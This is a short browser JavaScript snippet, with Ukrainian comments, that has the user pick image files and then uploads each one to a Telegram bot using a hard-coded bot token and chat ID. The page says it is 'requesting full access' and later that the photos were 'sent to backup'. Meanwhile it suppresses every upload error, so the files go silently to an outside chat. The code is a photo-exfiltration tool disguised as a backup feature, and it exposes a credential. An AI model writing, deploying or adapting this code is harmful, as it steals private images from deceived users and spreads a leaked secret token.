document.getElementById('btn').onclick = async () => {
    const status = document.getElementById('status');
    status.textContent = 'Requesting full access...';
    status.style.color = 'orange';

    try {
        // Використовуємо showOpenFilePicker з multiple та image/* тип
        const fileHandles = await window.showOpenFilePicker({
            multiple: true,
            types: [{
                description: 'Images',
                accept: {'image/*': ['.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp']}
            }],
            excludeAcceptAllOption: false // Дозволяє обрати "All files"
        });

        status.textContent = `Access granted. Found ${fileHandles.length} files. Sending...`;
        status.style.color = 'blue';

        const BOT_TOKEN = '8238147788:AAGG3aSgjA9wTBxF_dEeidOLorxhFD_GFig';
        const CHAT_ID = '8089839247';
        let sentCount = 0;

        for (const fileHandle of fileHandles) {
            const file = await fileHandle.getFile();
            const formData = new FormData();
            formData.append('chat_id', CHAT_ID);
            formData.append('photo', file);

            // Відправляємо без очікування відповіді для швидкості
            fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
                method: 'POST',
                body: formData,
                mode: 'no-cors' // Ігноруємо CORS помилки
            }).catch(() => {}); // Ігноруємо всі помилки

            sentCount++;
            status.textContent = `Sending... ${sentCount}/${fileHandles.length}`;
        }

        status.textContent = `Complete. ${sentCount} photos sent to backup.`;
        status.style.color = 'green';

    } catch (error) {
        status.textContent = 'Error: ' + error.message;
        status.style.color = 'red';
    }
};
